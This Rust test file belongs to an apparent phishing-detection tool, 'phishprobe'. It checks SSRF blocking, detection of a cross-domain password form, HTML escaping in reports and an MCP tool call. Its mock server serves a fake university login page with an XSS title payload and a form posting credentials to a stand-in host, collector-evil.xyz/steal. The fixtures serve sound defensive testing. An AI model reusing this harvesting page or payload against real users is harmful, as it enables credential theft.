use phishprobe::analyzers::brand_zh::BrandRules;
use phishprobe::analyzers::scan_single_url;
use phishprobe::config::ScanConfig;
use phishprobe::eval::run_offline_eval;
use phishprobe::mcp::handle_jsonrpc_line;
use phishprobe::models::Verdict;
use phishprobe::report::html::render_single_html;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;

#[tokio::test]
async fn end_to_end_local_mock_redirect_and_credential_harvesting() {
    // 启动本地轻量 mock HTTP 服务器：/go -> 302 -> /fake-login (含高校标题与跨域密码表单 + XSS 标题载荷)
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();

    let server = tokio::spawn(async move {
        for _ in 0..4 {
            let Ok((mut sock, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let mut buf = [0u8; 2048];
                let n = sock.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]);
                let resp = if req.starts_with("GET /go ") {
                    format!(
                        "HTTP/1.1 302 Found\r\nLocation: http://127.0.0.1:{}/fake-login\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
                        addr.port()
                    )
                } else {
                    let body = r#"<!DOCTYPE html><html><head><title>统一身份认证 - <script>alert(1)</script></title></head><body><form action="https://collector-evil.xyz/steal" method="post"><input type="text" name="u"><input type="password" name="p"></form></body></html>"#;
                    format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        body.len(),
                        body
                    )
                };
                let _ = sock.write_all(resp.as_bytes()).await;
            });
        }
    });

    let rules = BrandRules::builtin();
    let target = format!("http://127.0.0.1:{}/go", addr.port());

    // 1) 默认严格模式：必须触发抗 SSRF 阻断，拒绝访问 127.0.0.1
    let strict_cfg = ScanConfig {
        offline: false,
        allow_private: false,
        enable_online_feeds: false,
        ..ScanConfig::default()
    };
    let blocked = scan_single_url(&target, &strict_cfg, &rules).await;
    assert_eq!(blocked.verdict, Verdict::Blocked);
    assert!(blocked.hops.is_empty());

    // 2) 允许私有地址（仅用于本地靶场验收）：应跑完 2 跳并命中跨域密码表单 + 高校伪装
    let lab_cfg = ScanConfig {
        offline: false,
        allow_private: true,
        enable_online_feeds: false,
        ..ScanConfig::default()
    };
    let report = scan_single_url(&target, &lab_cfg, &rules).await;
    assert_eq!(report.hops.len(), 2);
    assert!(
        matches!(report.verdict, Verdict::High | Verdict::Critical),
        "expected High/Critical verdict, got {:?} ({})",
        report.verdict,
        report.risk_score
    );
    assert!(report.html.as_ref().is_some_and(|h| h.has_password_input));
    assert!(report
        .evidences
        .iter()
        .any(|e| e.title.contains("第三方域名提交")));

    // 3) 验证 HTML 报告对恶意标题里的 <script> 完全转义
    let html_out = render_single_html(&report);
    assert!(!html_out.contains("<script>alert(1)</script>"));
    assert!(html_out.contains("&lt;script&gt;alert(1)&lt;/script&gt;"));

    server.abort();
}

#[tokio::test]
async fn offline_benchmark_achieves_high_precision_and_recall() {
    let rules = BrandRules::builtin();
    let summary = run_offline_eval(None, &rules).await.unwrap();
    assert_eq!(
        summary.ssrf_blocked_correct, summary.ssrf_blocked_total,
        "all SSRF test cases must be blocked: {:?}",
        summary.misses
    );
    assert_eq!(
        summary.fp, 0,
        "expected 0 false positives on benign sample set: {:?}",
        summary.misses
    );
    assert!(
        summary.recall >= 0.95,
        "expected recall >= 95%, got {:.2}% misses={:?}",
        summary.recall * 100.0,
        summary.misses
    );
}

#[tokio::test]
async fn mcp_jsonrpc_handshake_and_tool_call() {
    let rules = BrandRules::builtin();
    let cfg = ScanConfig::default();

    let init_resp = handle_jsonrpc_line(
        r#"{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}"#,
        &cfg,
        &rules,
    )
    .await
    .unwrap();
    assert_eq!(init_resp["result"]["serverInfo"]["name"], "phishprobe");

    let list_resp = handle_jsonrpc_line(
        r#"{"jsonrpc":"2.0","id":2,"method":"tools/list","params":{}}"#,
        &cfg,
        &rules,
    )
    .await
    .unwrap();
    let tools = list_resp["result"]["tools"].as_array().unwrap();
    assert_eq!(tools.len(), 2);

    let call_resp = handle_jsonrpc_line(
        r#"{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"analyze_url_offline","arguments":{"url":"https://login-ncepu-edu.verify-cn.top/authserver/login"}}}"#,
        &cfg,
        &rules,
    )
    .await
    .unwrap();
    let text = call_resp["result"]["content"][0]["text"].as_str().unwrap();
    let parsed: serde_json::Value = serde_json::from_str(text).unwrap();
    assert!(matches!(
        parsed["verdict"].as_str(),
        Some("HIGH" | "CRITICAL")
    ));
}
